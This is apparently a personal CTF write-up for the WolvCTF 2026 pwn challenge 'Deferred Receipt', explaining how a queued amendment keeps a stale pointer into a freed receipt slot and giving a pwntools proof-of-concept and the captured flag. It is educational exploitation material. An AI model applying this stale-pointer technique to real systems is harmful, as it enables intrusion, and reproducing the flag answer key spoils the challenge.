---
title: Deferred Receipt - Stale Deferred Pointer and Slot Reuse
tags:
  - ctf
  - pwn
  - use-after-free
  - logic-bug
  - static-pie
  - wolvctf
status: complete
updated: 2026-11-22
---

# 06 - Deferred Receipt

**Service:** `nc deferred-receipt.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (8).gz` → `deferred-receipt`
**Flag:** `wctf{deferred_receipt_2b6f4058047e5aeb8e1a75aa}`

> [!abstract] One-line summary
> Queueing an amendment stores a pointer to a public receipt's "approval magic" field. Cancel that receipt, create a sealed receipt in the freed slot, then process the queue - the stale write now approves the sealed receipt.

## 1. Recon

```bash
$ file deferred-receipt
ELF 64-bit LSB pie executable, static-pie linked, stripped

$ checksec --file=deferred-receipt
RELRO           STACK CANARY      NX            PIE
Full RELRO      No canary found   NX enabled    PIE enabled
```

This is the hardest binary to *read* so far: stripped, static, PIE. But we do not need a stack overflow at all - the bug is in the program's logic.

## 2. Interacting with the service

```text
=== Bus Tracker-like menu ===
1. Create public receipt
2. Queue amendment
3. Cancel public receipt
4. Create sealed receipt
5. Process queue
6. Export sealed receipt
7. Exit
```

Basic flow:

- `1` → `Public receipt created. Receipt ID: 1001`
- `4` → `Sealed receipt created; awaiting approval. Receipt ID: 1002`
- `6` with `1002` → `Receipt not approved.`
- `2` asks for a public receipt ID and an amendment in **hex**
- `5` → `Amendment processed.`

So the sealed receipt needs an "approved" marker, and amendments are the only way to write to that marker.

## 3. Finding `main` in a stripped static PIE

Ghidra rebased the image so a hardcoded address missed. The reliable path is radare2:

```bash
readelf -h deferred-receipt | grep Entry    # 0x8c70
r2 -q -c 'pd 40 @ 0x8c70' deferred-receipt
```

In the entry code:

```asm
8c88  lea rdi, [main]        ; main = 0x8880
8c8f  call __libc_start_main
```

Then `pdf @ 0x8880` gives a `switch` with 8 cases. Follow the case for each menu option.

## 4. The data structures (recovered from the switch)

Three global parallel arrays:

| Address | Meaning |
|---|---|
| `0xd3200` | receipt IDs, `int[8]` |
| `0xd3220` | types, `int[8]`: `1` = public, `2` = sealed, `0` = free |
| `0xd3240` | 16-byte structs, one per slot |

The struct layout (stride `0x10`):

```text
offset 0x00  int  id
offset 0x04  int  ...
offset 0x08  int  ...
offset 0x0c  int  approval_magic    <- must equal 'SEAL' (0x4c414553)
```

And the deferred queue:

| Address | Meaning |
|---|---|
| `0xd31e0` | queue count (only 1 slot) |
| `0xd31e8` | **pointer** to a receipt's `approval_magic` field |
| `0xd31f0` | the value to write there (the amendment) |

## 5. What each menu option does

**Option 2 - queue amendment**

```text
if queue_count != 0: "queue is full"
read public_receipt_id, amendment_hex
find slot i where type[i] == 1 and id[i] == public_receipt_id
queue_count = 1
queue_ptr   = &struct[i].approval_magic     // address = 0xd3240 + i*16 + 0xc
queue_value = amendment_hex
```

**Option 3 - cancel public receipt**

```text
find slot i (type == 1, id matches)
type[i] = 0
memset(&struct[i], 0, 16)
id[i] = 0
```

**Option 5 - process queue**

```text
if queue_count != 0:
    *queue_ptr = queue_value      // blind write through the saved pointer
    queue_count = 0
    queue_ptr = 0
    queue_value = 0
```

**Option 6 - export sealed receipt**

```text
find slot i where type[i] == 2 and id[i] == input
if struct[i].approval_magic == 'SEAL':
    fopen("/flag"); print it
else:
    "Receipt not approved."
```

## 6. The flaw

The queue stores **an address**, not an object identity. Between queueing and processing we can:

1. cancel the public receipt, freeing its slot;
2. create a sealed receipt, which reuses the first free slot;
3. process the queue - the saved pointer still points at slot 0's magic field, which now belongs to the **sealed** receipt.

This is a use-after-free in spirit: a reference outlives the object and is re-bound to a new object occupying the same storage.

## 7. The exploit, step by step

| Step | Action | State |
|---|---|---|
| 1 | Create public receipt | ID 1001, slot 0, type 1 |
| 2 | Queue amendment `4c414553` on 1001 | pointer = `&slot0.magic`, value = `'SEAL'` |
| 3 | Cancel receipt 1001 | slot 0 type = 0, struct zeroed |
| 4 | Create sealed receipt | ID 1002, **slot 0 reused**, type 2 |
| 5 | Process queue | `*ptr = 0x4c414553` → slot 0 magic = `SEAL` |
| 6 | Export sealed receipt 1002 | approved → `/flag` printed |

`4c414553` is the little-endian hex of the ASCII string `SEAL` (`S=0x53`, `E=0x45`, `A=0x41`, `L=0x4c`).

## 8. Full PoC

```python
from pwn import *

context.log_level = 'warn'
io = remote('deferred-receipt.wolvctf-2026.kctf.cloud', 1337)

def menu(choice, prompts=()):
    io.recvuntil(b'Choice: ')
    io.sendline(str(choice).encode())
    for prompt, answer in prompts:
        io.recvuntil(prompt)
        io.sendline(answer)

menu(1)                                      # public -> 1001
menu(2, [(b'Public receipt ID: ', b'1001'),
         (b'Amendment (hex): ', b'4c414553')])
menu(3, [(b'Public receipt ID: ', b'1001')])
menu(4)                                      # sealed -> 1002 (reuses slot 0)
menu(5)                                      # process queue
menu(6, [(b'Sealed receipt ID: ', b'1002')])
print(io.recvall(timeout=3).decode())
```

> [!warning] Menu helper pitfall
> My first helper consumed the trailing `Choice: ` prompt inside each call, so the next call waited forever. The fix: `recvuntil(b'Choice: ')` at the **start** of the helper and never at the end; read the final output with `recvall()`.

## 9. Output

```text
Sealed receipt ID:
wctf{deferred_receipt_2b6f4058047e5aeb8e1a75aa}
```

## 10. Lessons

- When a program stores a pointer, ask: **what happens between storing and using it?**
- Slot-based allocators reuse freed indices; stale references silently rebind.
- "Processed in batches / deferred" in a challenge description is a strong hint that the check and the use are separated in time.
- For stripped static binaries, `strings` + entry-point analysis + the menu switch table is enough. Full decompilation is optional.

## Next

[[07 - Gate 7]] - back to a classic stack overflow, this time with a function argument and an exact-size read.
